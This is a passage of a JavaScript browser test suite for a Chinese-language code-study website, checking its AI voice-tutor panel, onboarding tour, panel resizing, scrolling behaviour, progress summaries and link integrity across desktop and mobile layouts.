    await b.js(`document.querySelector('.tv-body').click()`); assert.equal(await b.js(`document.querySelector('.tv-more').hidden`), true, '按別處就收起');
    // 打字：有字才出現送出
    await b.js(`(()=>{const i=document.querySelector('.tv-say input');i.value='為什麼'})()`); assert.ok(await b.js(`bar().length===4&&bar().every(hit)`), '打字時每一顆都按得到'); await b.js(`document.querySelector('.tv-say input').form.requestSubmit()`); await reach('送出後');

    // 等作答
    await probe(b, p); await wait(200); assert.deepEqual(await b.js(main), [], '等作答時沒有主按鈕'); await reach('等作答');
    const seen = `(()=>{const f=document.querySelector('.tv-body').getBoundingClientRect(),c=[...document.querySelectorAll('.tv .tq:not([data-done])')].at(-1),ok=e=>{const r=e.getBoundingClientRect();return r.top>=f.top-1&&r.bottom<=f.bottom+1};return [ok(c.querySelector('.tq-q')),[...c.querySelectorAll('.tq-opt')].filter(e=>ok(e)&&hit(e)).length]})()`;
    const [question, options] = await b.js(seen); assert.ok(question && options >= 2, `題目 ${question}，露出 ${options} 個選項`);
    if (!side) assert.ok((await box())[3] <= 664 * .65 + 1 && await b.js(`getComputedStyle(document.body).paddingBottom`) === `${664 * .65}px`, '高到 65dvh');
    await answer(b, p, 0); if (!side) assert.ok((await box())[3] <= 332, '作答後恢復');

    // 講解中：插話是唯一的主按鈕
    await b.js('voice(20)'); await p.until(`${main}.join()==='我要插話'`, '講解中'); assert.deepEqual(await b.js(bar), ['打字', '我要插話', '暫停', '⋯']); await reach('講解中');
    await p.click('[data-do=hush]'); await p.until(`!${main}.length`, '插話後');
    // 上完一節，家教還在講答案：最擠的一刻
    await confirm(b, p); await answer(b, p, bank.sections[0].confirm[0].options.findIndex(o => o.correct)); await b.js('voice(20)');
    await p.until(`${bar}.join()==='打字,我要插話,進入下一節,暫停,⋯'`, '上完一節'); await reach('上完一節'); assert.deepEqual(await b.js(main), ['進入下一節']);
    await p.click('[data-do=pause]'); await p.until(`${main}.join()==='繼續'`, '暫停'); await reach('暫停');
    await p.press('結束並存筆記'); await p.has('筆記和逐字稿已存');
    // 最後一節上完：主按鈕換成結束
    await begin(b, p, url, view, N); await help(); await probe(b, p); await answer(b, p, 0); await confirm(b, p); await answer(b, p, bank.sections[N - 1].confirm[0].options.findIndex(o => o.correct));
    await p.until(`${main}.join()==='結束並存筆記'`, '最後一節'); await reach('最後一節'); await p.click('[data-do=stop]'); await p.has('筆記和逐字稿已存');
    assert.equal(await b.js(`document.documentElement.scrollWidth<=innerWidth`), true, '沒有橫向溢出');
  });
});

test('網站版：使用導覽從首頁走到設定好 key；彈窗都在畫面裡；只自動出現一次', { skip, timeout: 120000 }, async t => {
  const s = await site(t);
  for (const view of [{ width: 1440, height: 900, theme: 'light' }, { width: 390, height: 664, theme: 'dark' }]) await browser(async b => {
    const p = driver(b), step = async title => {
      await p.until(`document.querySelector('.tour h2')?.textContent===${q(title)}`, title); await new Promise(r => setTimeout(r, 700));
      const r = await b.js(`(()=>{const b=document.querySelector('.tour').getBoundingClientRect(),t=document.querySelector('.tour-ring').getBoundingClientRect(),f=document.querySelector('.tv:not([hidden])')?.getBoundingClientRect();return{inside:b.left>=0&&b.top>=0&&b.right<=innerWidth+1&&b.bottom<=innerHeight+1,ring:t.width>0&&t.top<innerHeight&&t.bottom>0,side:document.querySelector('.tour').dataset.side,small:[...document.querySelectorAll('.tour button')].filter(e=>e.offsetParent&&e.offsetHeight<40).length,over:document.documentElement.scrollWidth>innerWidth,covers:!!f&&b.right>f.left+1&&b.bottom>f.top+1}})()`);
      assert.ok(r.inside && r.ring && (r.side || title === '每一節先猜一題') && /* 小手機上題目比較長，彈窗貼在畫面底部 */ !r.small && !r.over && !r.covers, `${title} ${view.width}：${q(r)}`);
    }, next = () => p.click('.tour-next');
    await b.open(`${s.url}/`, view); await step('從這裡開始讀'); await next(); await step('進度存在這個瀏覽器'); await next();
    await step('每一節先猜一題'); await next(); await step('想用說的上課，按這裡'); await next();
    await step('先拿一把 API key'); await next(); await step('把 key 貼在這裡'); await fill(b, KEY); await step('存好 key，就按「開始」');
    await next(); assert.equal(await b.js(`!!document.querySelector('.tour,.tour-ring')`), false);
    await b.open(`${s.url}/`, view); await new Promise(r => setTimeout(r, 800)); assert.equal(await b.js(`!!document.querySelector('.tour')`), false, '第二次來不再跳出來');
    await p.click('[data-tour=start]'); await step('從這裡開始讀');
  });
});

test('網站版：首頁的主按鈕、頂列入口，手機上進度頁只展開目前這一章', { skip, timeout: 60000 }, async t => {
  const s = await site(t), view = { width: 390, height: 664, theme: 'light' };
  await browser(async b => {
    const p = driver(b), go = `(()=>{const e=document.querySelector('.tp-go a.main');return e&&[e.textContent,new URL(e.href).pathname+new URL(e.href).hash,Math.round(e.getBoundingClientRect().bottom)<=innerHeight]})()`;
    const top = `[...document.querySelectorAll('.top>a,.top>button')].filter(e=>e.offsetParent).map(e=>e.textContent)`, opened = `[...document.querySelectorAll('.c')].filter(e=>e.querySelector('ul').offsetParent).map(e=>e.id)`;
    await b.open(`${s.url}/`, view); await b.js(`localStorage.setItem('tutor:tour','1')`); // 使用導覽另外測
    await b.open(`${s.url}/`, view); assert.deepEqual(await b.js(go), ['從 1-1 開始', '/codestory/01-overview/01-where-it-runs#s1', true]);
    assert.deepEqual(await b.js(`[...document.querySelectorAll('h2')].map(e=>e.textContent).slice(-2)`), ['全部章節', '怎麼用']);
    await b.open(`${s.url}/codestory/`, view); assert.deepEqual(await b.js(opened), ['ch1']);
    await b.js(`localStorage.setItem('tutor:progress',JSON.stringify({${q(ID)}:{1:{s:'passed',by:'quiz',at:1}}}))`);
    await b.open(`${s.url}/`, view); assert.deepEqual(await b.js(go), ['接著學 2-1', `/codestory/${ID}#s2`, true]);
    await b.open(`${s.url}/codestory/`, view); assert.deepEqual(await b.js(opened), ['ch2']);
    await p.click('#ch2 .tg'); await p.click('.jump a[href="#ch5"]'); assert.deepEqual(await b.js(opened), ['ch5']);
    await b.open(`${s.url}/codestory/`, VIEW); assert.equal(await b.js(`${opened}.length`), 26, '電腦上全部展開');
    for (const u of ['/', '/settings', '/privacy', '/codestory/', '/codestory/02-data-structures/', `/codestory/${ID}`]) { await b.open(s.url + u, view); assert.deepEqual(await b.js(top), ['首頁', ...(u === '/' ? ['使用導覽'] : []), '進度', '設定', '主題'], u); assert.equal(await b.js(`document.documentElement.scrollWidth<=innerWidth&&document.querySelector('.top').offsetHeight<60`), true, u); }
    assert.match(await b.js(`document.querySelector('#crumb').textContent`), /Ch2/);
  });
});

test('網站版：首頁、進度頁、章節目錄頁的人數和標題同一行靠右；數字很大也不溢出', { skip, timeout: 60000 }, async t => {
  const s = await site(t), lessons = Object.fromEntries(['01-overview/01-where-it-runs', ID, '02-data-structures/02-hlist'].map((id, i) => [id, i === 1 ? [12345, 6789] : [1, 0]]));
  await browser(async b => {
    const p = driver(b);
    await b.send('Page.addScriptToEvaluateOnNewDocument', { source: `localStorage.setItem('tutor:tour','1');{const f=fetch;window.fetch=(u,o)=>String(u).startsWith('/api/stats')?Promise.resolve(new Response(${q(JSON.stringify({ lessons }))})):f(u,o)}` });
    // 每個人數：文字、和標題第一行同高、在標題右邊、右緣對齊、沒有超出自己的框
    const seen = `[...document.querySelectorAll('.sc')].filter(e=>e.offsetParent).map(e=>{const a=e.previousElementSibling,r=e.getBoundingClientRect(),t=a.getBoundingClientRect(),row=e.parentElement.getBoundingClientRect();return{text:e.textContent.replace(/\\u00a0/g,' '),line:r.top<t.bottom&&r.bottom>t.top,right:r.left>=t.right-1&&r.right<=row.right+1,edge:Math.round(row.right-r.right),fit:e.scrollWidth<=e.clientWidth+1,title:t.width}})`;
    for (const width of [1280, 390]) for (const [url, n] of [['/', 3], ['/codestory/', 3], ['/codestory/02-data-structures/', 2]]) {
      await b.open(s.url + url, { width, height: 900, theme: 'light' }); await p.until(`document.querySelector('.sc')`, `${url} 的人數`);
      if (url === '/') { assert.deepEqual(await b.js(`[...document.querySelectorAll('.ch details[open]')].map(e=>e.dataset.ch)`), ['1'], '先展開接著要學的那一章'); await p.click('.ch [data-ch="2"] summary'); }
      await b.js(`document.querySelectorAll('.c.shut .tg').forEach(e=>e.closest('#ch2')&&e.click())`);
      const got = await b.js(seen), at = `${url} ${width}`; assert.ok(got.length >= (url === '/codestory/' && width === 390 ? 2 : n), at);
      for (const x of got) { assert.ok(x.line && x.right && x.fit && x.title > 100, `${at} ${q(x)}`); if (url === '/' || width === 390) assert.ok(x.edge <= 1, `${at} ${q(x)}`); }
      assert.ok(got.some(x => x.text === '12345 人上過，6789 人上完'), at);
      assert.equal(await b.js(`document.documentElement.scrollWidth<=innerWidth`), true, at);
    }
    await b.open(`${s.url}/`, VIEW); assert.equal(await b.js(`document.querySelectorAll('.eps li[data-bank] a').length`), 150);
  });
});

test('網站版：拖曳和鍵盤調整家教面板寬度；有上下限、記得住；手機版面不受影響', { skip, timeout: 120000 }, async t => {
  const s = await site(t), url = `${s.url}/codestory/${ID}`, bank = require(`../bank/${ID}.json`), wide = { width: 1440, height: 900, theme: 'light' };
  await browser(async b => {
    const p = driver(b);
    const state = () => b.js(`(()=>{const g=document.querySelector('.tv-grip'),r=document.querySelector('.tv').getBoundingClientRect(),a=document.querySelector('article').getBoundingClientRect(),n=k=>+g.getAttribute('aria-'+k);
      return {w:Math.round(r.width),now:n('valuenow'),min:n('valuemin'),max:n('valuemax'),clear:a.right<=r.left,text:Math.round(a.width),toc:!!document.querySelector('nav.toc').offsetParent,over:document.documentElement.scrollWidth>innerWidth,saved:localStorage.getItem('tutor:panel-width')}})()`);
    const mouse = (type, x, more) => b.send('Input.dispatchMouseEvent', { type, x, y: 300, button: 'left', buttons: type === 'mouseReleased' ? 0 : 1, clickCount: 1, ...more });
    const frame = () => b.js('new Promise(r=>requestAnimationFrame(()=>requestAnimationFrame(r)))');
    const drag = async (from, to) => { await mouse('mousePressed', from); for (const k of [.3, .7, 1]) await mouse('mouseMoved', from + (to - from) * k); await mouse('mouseReleased', to); await frame(); return state(); };
    const KEYS = { ArrowLeft: 37, ArrowRight: 39, Home: 36, End: 35, Enter: 13 };
    const key = async (k, modifiers = 0) => { for (const type of ['keyDown', 'keyUp']) await b.send('Input.dispatchKeyEvent', { type, key: k, code: k, windowsVirtualKeyCode: KEYS[k], modifiers }); return state(); };
    const show = async view => { await b.open(url, view); await p.until(`document.querySelector('.tv-open')`); await p.click('.tv-open'); return state(); };
    const good = (r, w, what) => { assert.deepEqual([r.w, r.now, r.clear, r.over], [w, w, true, false], what); return r; };

    let r = good(await show(wide), 400, '預設寬度');
    assert.deepEqual([r.toc, r.saved, r.min, r.max], [true, null, 320, 720]);
    // 正在讀的那一段留在原位
    await b.js(`document.documentElement.style.scrollBehavior='auto';document.querySelector('#s3').scrollIntoView();window.at=[...document.querySelectorAll('article h2, article p, article pre, article figure')].find(e=>!e.closest('.tq')&&e.getBoundingClientRect().top>=56);window.y0=at.getBoundingClientRect().top`);
    r = good(await drag(1040, 900), 540, '往左拖就變寬'); assert.deepEqual([r.saved, r.toc], ['540', false], '放開才存；放不下目錄就收起');
    assert.ok(Math.abs(await b.js(`at.getBoundingClientRect().top-y0`)) < 2, '正文跳走了');
    assert.equal(await b.js(`document.body.classList.contains('tv-drag')||!!String(getSelection())`), false, '放開後還在拖曳，或選到了文字');
    good(await drag(900, 100), 720, '最寬'); r = good(await drag(720, 1430), 320, '最窄'); assert.equal(r.toc, true);
    await mouse('mouseMoved', 700, { button: 'none', buttons: 0 }); await frame(); good(await state(), 320, '放開之後移動滑鼠不再調整');

    // 鍵盤
    await b.js(`document.querySelector('.tv-grip').focus()`);
    good(await key('ArrowLeft'), 336); good(await key('ArrowLeft', 8), 400); good(await key('ArrowRight'), 384); good(await key('End'), 720); good(await key('ArrowLeft'), 720, '不超過上限'); good(await key('Home'), 320); good(await key('Enter'), 400, '還原');
    good(await key('ArrowLeft', 8), 464);
    // 重新整理後記得；視窗變窄先縮小，變寬再回來
    r = good(await show(wide), 464, '重新整理'); assert.equal(r.saved, '464');
    await b.js(`localStorage.setItem('tutor:panel-width','700')`); good(await show(wide), 700);
    for (const [width, w] of [[1024, 544], [900, 420], [1440, 700]]) { await b.send('Emulation.setDeviceMetricsOverride', { width, height: 900, deviceScaleFactor: 1, mobile: false }); await frame(); r = good(await state(), w, `視窗寬 ${width}`); assert.equal(r.saved, '700'); assert.ok(r.text >= 440, `正文只剩 ${r.text}`); }
    // 連按兩下還原；存壞的值當成沒存
    for (const clickCount of [1, 2]) { await mouse('mousePressed', 740, { clickCount }); await mouse('mouseReleased', 740, { clickCount }); } await frame(); good(await state(), 400, '連按兩下');
    for (const bad of ['abc', '-5', '99999', '']) { await b.js(`localStorage.setItem('tutor:panel-width',${q(bad)})`); good(await show(wide), 400, `存著 ${q(bad)}`); }

    // 手機：存著很寬的寬度也不影響，沒有拖曳把手
    await b.js(`localStorage.setItem('tutor:panel-width','700')`);
    for (const [width, height, w] of [[390, 844, 390], [390, 664, 390], [844, 390, 380], [932, 430, 419]]) {
      r = await show({ width, height, theme: 'light' });
      assert.deepEqual([r.w, r.over, r.toc && width > height, await b.js(`getComputedStyle(document.querySelector('.tv-grip')).display`)], [w, false, false, 'none'], `${width}x${height}`);
    }
  });
  // 按鈕最多的一刻：預設寬度是一排；最窄時可以折成兩排，但都在面板裡、都按得到
  for (const [width, rows] of [[400, 1], [320, 2]]) await browser(async b => {
    const p = driver(b); await b.send('Page.addScriptToEvaluateOnNewDocument', { source: `try{localStorage.setItem('tutor:panel-width','${width}')}catch{}` });
    await begin(b, p, url, wide); await probe(b, p); await answer(b, p, 0); await confirm(b, p); await answer(b, p, bank.sections[0].confirm[0].options.findIndex(o => o.correct)); await b.js('voice(20)');
    const bar = `[...document.querySelectorAll('.tv-ft>button,.tv-ft>.tv-say>input')].filter(e=>e.offsetParent)`;
    await p.until(`${bar}.length===5`, '上完一節');
    const at = await b.js(`${bar}.map(e=>{const r=e.getBoundingClientRect();return [e.textContent||e.placeholder,Math.round(r.left),Math.round(r.right),Math.round(r.top),Math.round(r.height),e.contains(document.elementFromPoint(r.x+r.width/2,r.y+r.height/2))]})`);
    assert.equal(new Set(at.map(x => x[3])).size, rows, q(at)); assert.ok(at.every(x => x[1] >= 1440 - width && x[2] <= 1440 && x[4] >= 40 && x[5]), q(at));
  });
});

test('網站版：往上看時字幕、系統訊息、新題目都不搶捲軸；滑回底部恢復跟隨；自己的操作會回到底部', { skip, timeout: 120000 }, async t => {
  const s = await site(t);
  await Promise.all([{ width: 1280, height: 600, theme: 'light' }, { width: 390, height: 844, theme: 'dark' }, { width: 844, height: 390, theme: 'light' }].map(view => browser(async b => {
    const p = driver(b), at = `${view.width}x${view.height} `, wait = ms => new Promise(r => setTimeout(r, ms));
    await begin(b, p, `${s.url}/codestory/${ID}`, view);
    await b.js(`window.box=document.querySelector('.tv-body');window.gap=()=>box.scrollHeight-box.scrollTop-box.clientHeight;window.part=t=>__ws.rx({serverContent:{outputTranscription:{text:t}}})`);
    const latest = `!!document.querySelector('.tv-latest')?.offsetParent`, top = () => b.js('box.scrollTop'), stream = async (n = 6) => { for (let i = 0; i < n; i++) { await b.js(`part('這是串流的字幕，一小段一小段來。')`); await wait(15); } };
    const wheel = async deltaY => { const [x, y] = await b.js(`(()=>{const r=box.getBoundingClientRect();return [r.x+r.width/2,r.y+r.height/2]})()`); await b.send('Input.dispatchMouseEvent', { type: 'mouseWheel', x, y, deltaX: 0, deltaY }); await wait(250); };
    const following = async what => { await stream(); await wait(60); assert.ok(await b.js('gap()') <= 1, at + what); assert.equal(await b.js(latest), false, at + what); };
    /** 往上捲，再確認這個動作不會動到畫面，而且出現按鈕 */
    const still = async (what, act) => { const y = await top(); assert.ok(await b.js('gap()') > 24, at + what); await act(); await wait(80); assert.equal(await top(), y, at + what); assert.equal(await b.js(latest), true, at + what); };

    await stream(40); await following('預設跟隨');
    // 離底 24px 以內還算在底部，超過才停
    await b.js('box.scrollTop-=20'); await wait(60); await following('只捲 20px');
    await b.js('box.scrollTop-=40'); await wait(60); assert.equal(await b.js(latest), false, at + '還沒有新內容，不用按鈕'); await still('只捲 40px', stream);
    await wheel(5000); await following('用滾輪滑回底部');
    await wheel(-150); await still('字幕', stream);
    // 口頭同意換節：程式自己加上「第 2 節」這行系統訊息，使用者沒有按任何東西
    const notes = `[...box.querySelectorAll('.sys')].filter(e=>e.textContent.startsWith('第 2 節')).length`; assert.equal(await b.js(notes), 0);
    await still('系統訊息', async () => { await b.js(`__ws.rx({serverContent:{inputTranscription:{text:'跳過這一節'}}});__ws.rx({toolCall:{functionCalls:[{id:'n',name:'next_section',args:{skip:true}}]}});say('好。')`); await p.until(`${notes}===1`, '第 2 節的系統訊息'); });
    await p.has('換你');
    await still('新題目', () => probe(b, p));
    // 按鈕在面板裡、按得到，沒有蓋住對話
    assert.deepEqual(await b.js(`(()=>{const e=document.querySelector('.tv-latest'),r=e.getBoundingClientRect(),v=document.querySelector('.tv').getBoundingClientRect();return [e===document.elementFromPoint(r.x+r.width/2,r.y+r.height/2),r.left>=v.left&&r.right<=v.right,r.height>=40,r.top>=box.getBoundingClientRect().bottom-1]})()`), [true, true, true, true], at);
    await p.click('.tv-latest'); await wait(60); assert.ok(await b.js('gap()') <= 1, at + '按鈕回到底部'); assert.equal(await b.js('document.activeElement===box'), true, '按鈕消失後焦點還在面板'); await following('按鈕之後');

    // 點選答案、打字送出、換節：回到底部並恢復跟隨
    await wheel(-150); await still('作答前', stream); await answer(b, p, 0); await following('作答');
    await wheel(-150); await still('打字前', stream);
    await b.js(`(()=>{const i=document.querySelector('.tv-say input');i.value='為什麼？';i.form.requestSubmit()})()`); await following('打字送出');
    // 調整面板寬度（字會重新折行）不算使用者往上捲
    if (view.width >= 900) for (const keys of [['Home', 'ArrowLeft'], ['Home', 'End'], ['Enter']]) {
      await stream(30);
      for (const key of keys) { await b.js(`document.querySelector('.tv-grip').dispatchEvent(new KeyboardEvent('keydown',{key:${q(key)},bubbles:true}))`); await wait(80); assert.ok(await b.js('gap()') <= 1, `${at}調整寬度 ${key}`); }
      await following(`調整寬度 ${keys}`);
    }
    // 收起再打開：跟隨中就在最新的地方，正在往上看就留在原處
    await p.click('.tv-x'); await stream(); await p.click('.tv-open'); await wait(60); assert.ok(await b.js('gap()') <= 1, at + '打開後在底部');
    await wheel(-150); const y = await top(); await p.click('.tv-x'); await stream(); await p.click('.tv-open'); await wait(60); assert.equal(await top(), y, at + '打開後留在原處');
    await b.js(`document.querySelector('[data-do=skip]').click()`); await p.has('第 3 節：'); await following('換節');
    // 開新的一堂課
    await stream(40); await wheel(-150); await still('下課前', stream); await p.press('結束並存筆記'); await p.has('筆記和逐字稿已存'); await p.has('下載逐字稿'); await wait(60); assert.ok(await b.js('gap()') <= 1, at + '下課後看得到下載');
    await b.js('box.scrollTop=0'); await wait(60); await p.click('[data-do=start]'); await p.has('換你'); await stream(40); await following('開課');
  })));
});

test('網站版：站內連結不再轉址；人數換頁共用；連不上時設定頁照實說；全部清除會刪掉暫存；新讀者仍看到導覽', { skip, timeout: 60000 }, async t => {
  const s = await site(t);
  await browser(async b => {
    const p = driver(b), CACHE = `localStorage.getItem('study-count-cache')`;
    await b.send('Page.addScriptToEvaluateOnNewDocument', { source: `{const f=fetch;window.__gets=0;window.fetch=(u,o)=>String(u).startsWith('/api/stats')?(window.__gets++,sessionStorage.getItem('down')?Promise.reject(new TypeError('x')):Promise.resolve(Response.json({lessons:{${q(ID)}:[7,3]}}))):f(u,o)}` });
    await b.open(`${s.url}/codestory/${ID}`, VIEW); await p.until(CACHE, '暫存'); assert.equal(await b.js('__gets'), 1);
    await b.open(`${s.url}/`, VIEW); await p.until(`document.querySelector('.tour-pop,.tour,[class^=tour]')`, '自動出現的導覽');
    for (const url of ['/', '/codestory/', '/codestory/02-data-structures/', `/codestory/${ID}`, '/codeviz/02-data-structures/intro']) {
      await b.open(s.url + url, VIEW);
      if (!url.startsWith('/codeviz')) { await p.until(`document.querySelector('.sc:not([hidden])')`, `${url} 的人數`); assert.equal(await b.js('__gets'), 0, url); }
      const links = await b.js(`[...new Set([...document.querySelectorAll('a[href]')].filter(a=>a.origin===location.origin).map(a=>a.pathname))]`); assert.ok(links.length > 0, url);
      for (const l of links) { const r = await fetch(s.url + l, { method: 'HEAD', redirect: 'manual' }); assert.equal(r.status, 200, `${url} → ${l}`); }
    }
    await b.open(`${s.url}/codestory/02-data-structures/`, VIEW); assert.ok(await b.js(`document.querySelectorAll('.ch .tp-row').length`) > 3, '章節目錄的進度列還在');
    await b.js(`sessionStorage.setItem('down','1')`); await b.open(`${s.url}/settings`, VIEW); await p.has('排名暫時連不上');
    await p.press('全部清除'); await p.press('確定全部清除'); await p.until(`${CACHE}===null&&document.readyState==='complete'`, '暫存清掉');
  });
});

test('網站版：本回小結的主按鈕是下一回；沒學過的收起來；章末去全書進度', { skip, timeout: 60000 }, async t => {
  const s = await site(t);
  await browser(async b => {
    const p = driver(b), mark = (n, v) => b.js(`TutorProgress.set(${q(ID)},${n},${q(v)},'manual')`), main = `[...document.querySelectorAll('.tq-sum .tq-btn.main')].map(e=>e.textContent)`, list = `document.querySelector('.tq-sum details')`;
    for (const width of [1280, 390]) {
      const view = { width, height: 844, theme: width === 390 ? 'dark' : 'light' };
      await b.open(`${s.url}/codestory/${ID}`, view); await b.js(`localStorage.clear()`); await b.open(`${s.url}/codestory/${ID}`, view); await p.until(`document.querySelector('.tq-sum')`);
      assert.deepEqual(await b.js(main), ['下一回：hash table 的串列只放一個頭指標']);
      assert.deepEqual(await b.js(`[${list}.open,${list}.querySelector('summary').textContent,${list}.querySelectorAll('li').length]`), [false, '還沒學過 5 節', 5]);
      assert.equal(await b.js(`document.documentElement.scrollWidth<=innerWidth&&[...document.querySelectorAll('.tq-sum .tq-btn,.tq-sum summary')].every(e=>e.getBoundingClientRect().height>=40)`), true, `${width}：按得到也不溢出`);
      await b.js(`document.querySelector('.tq-sum summary').focus()`); await p.click('.tq-sum summary'); await mark(1, 'passed'); await mark(2, 'review');
      assert.deepEqual(await b.js(`[${list}.open,${list}.querySelector('summary').textContent,document.activeElement===${list}.querySelector('summary')]`), [true, '還沒學過 3 節', true], '重畫後仍是展開的，焦點還在');
      assert.equal(await b.js(`!!document.querySelector('.tq-sum > ul a[href="#s2"]').offsetParent&&document.querySelector('.tq-sum').textContent.includes('1 / 5 節學過')`), true, '待複習直接看得到');
      for (const n of [2, 3, 4, 5]) await mark(n, 'passed');
      assert.deepEqual(await b.js(`[document.querySelector('.tq-sum b').textContent,!!${list}]`), ['這一回學完了，5 / 5 節學過', false]);
    }
    await p.click('.tq-sum .tq-btn.main'); await p.until(`location.pathname.endsWith('/02-hlist')&&document.querySelector('.tq-sum')`, '到下一回');
    await b.open(`${s.url}/codestory/02-data-structures/05-maple-tree`, VIEW); await p.until(`document.querySelector('.tq-sum')`);
    assert.deepEqual(await b.js(main), ['看全書進度'], '沒有標記時，那一頁是從頭開始，不寫接著學');
    await b.js(`TutorProgress.set(TUTOR_BANK.id,1,'passed','manual')`); assert.deepEqual(await b.js(main), ['看全書進度，接著學']);
    await p.click('.tq-sum .tq-btn.main'); await p.until(`/^\\/codestory\\/?$/.test(location.pathname)&&document.querySelector('.tp-go')`, '到全書進度');
  });
});

test('網站版：打開家教時選好正在讀的那一節；自己選過就不改；上課中不動', { skip, timeout: 60000 }, async t => {
  const s = await site(t);
  await browser(async b => {
    const p = driver(b), val = `document.querySelector('.tv select').value`, shut = () => p.click('.tv-x');
    const at = sel => b.js(`(()=>{document.documentElement.style.scrollBehavior='auto';const e=${sel ? `document.querySelector(${q(sel)})` : 'null'};scrollTo(0,e?e.getBoundingClientRect().top+scrollY-100:0)})()`);
    for (const width of [1280, 390]) {
      await b.open(`${s.url}/codestory/${ID}`, { width, height: 844, theme: 'light' }); await p.until(`document.querySelector('.tv-open')`);
      for (const [sel, want] of [['#s3', '3'], [null, '1'], ['#s5', '5'], ['#recap', '1'], ['#verify', '1']]) { await at(sel); await p.click('.tv-open'); assert.equal(await b.js(val), want, `${width} ${sel}`); await shut(); }
    }
    assert.equal(s.gemini.log.mints.length, 0, '打開面板不連線');
    await at('#s3'); await p.click('.tv-open'); await b.js(`(()=>{const e=document.querySelector('.tv select');e.value='5';e.dispatchEvent(new Event('change',{bubbles:true}))})()`); await shut();
    await at('#s2'); await p.click('.tv-open'); assert.equal(await b.js(val), '5', '自己選過的不改');

    await b.open(`${s.url}/codestory/${ID}`, VIEW); await p.until(`document.querySelector('.tv-open')`); await at('#s3'); await p.click('.tv-open'); await p.until(`document.querySelector('.tk')`); await fill(b, KEY);
    await b.js('AudioContext.prototype.resume=async()=>{}'); await p.click('[data-do=start]'); await p.until(`/第 3 節/.test(document.querySelector('.tv-body').textContent)`, '從第 3 節上課');
    await shut(); await at('#s1'); await p.click('.tv-open');
    assert.deepEqual(await b.js(`[${val},document.querySelector('.tv select').hidden,/第 1 節/.test(document.querySelector('.tv-body').textContent)]`), ['3', true, false], '課還在第 3 節');
  });
});

test('網站版：首頁章節分成九部，有副標；沒開始不畫進度條', { skip, timeout: 60000 }, async t => {
  const s = await site(t);
  await browser(async b => {
    const bars = `[...document.querySelectorAll('.tp-bar')].map(e=>e.parentElement.dataset.tpCh||'all')`;
    await b.open(`${s.url}/`, VIEW); await b.js(`localStorage.setItem('tutor:tour','1')`);
    for (const width of [1440, 390, 360]) {
      await b.open(`${s.url}/`, { width, height: 844, theme: 'light' });
      assert.deepEqual(await b.js(`[document.querySelectorAll('.part h3').length,document.querySelectorAll('.ch .sub').length,document.querySelectorAll('.ch details').length]`), [9, 26, 26]);
      assert.deepEqual(await b.js(bars), [], '新讀者沒有空的進度條');
      assert.equal(await b.js(`document.documentElement.scrollWidth<=innerWidth&&[...document.querySelectorAll('.ch .sub')].every(e=>e.scrollWidth<=e.clientWidth+1&&e.scrollHeight<=e.clientHeight+1&&e.getBoundingClientRect().top>=e.parentElement.querySelector('.tt').getBoundingClientRect().bottom-1)`), true, `${width}：副標完整，在章名下面`);
      assert.equal(await b.js(`document.querySelector('.tp-go a').getBoundingClientRect().bottom<=innerHeight`), true);
    }
    // 真的用鍵盤：焦點移到 Ch2，按 Enter 展開，外框看得到
    await b.js(`document.querySelector('.tp-sum a:last-of-type').focus()`);
    const key = async (k, code, text) => { await b.send('Input.dispatchKeyEvent', { type: 'keyDown', key: k, code: k, windowsVirtualKeyCode: code, text }); await b.send('Input.dispatchKeyEvent', { type: 'keyUp', key: k, code: k, windowsVirtualKeyCode: code }); };
    for (let i = 0; i < 20 && !(await b.js(`document.activeElement.matches('[data-ch="2"] summary')`)); i++) await key('Tab', 9);
    assert.equal(await b.js(`document.activeElement.matches('[data-ch="2"] summary')&&getComputedStyle(document.activeElement).outlineStyle==='solid'`), true, '焦點看得到');
    await key('Enter', 13, '\r'); assert.equal(await b.js(`document.querySelector('[data-ch="2"]').open`), true);
    await b.js(`TutorProgress.set(${q(ID)},1,'passed','manual')`); assert.deepEqual(await b.js(bars), ['all', '2']);
  });
});
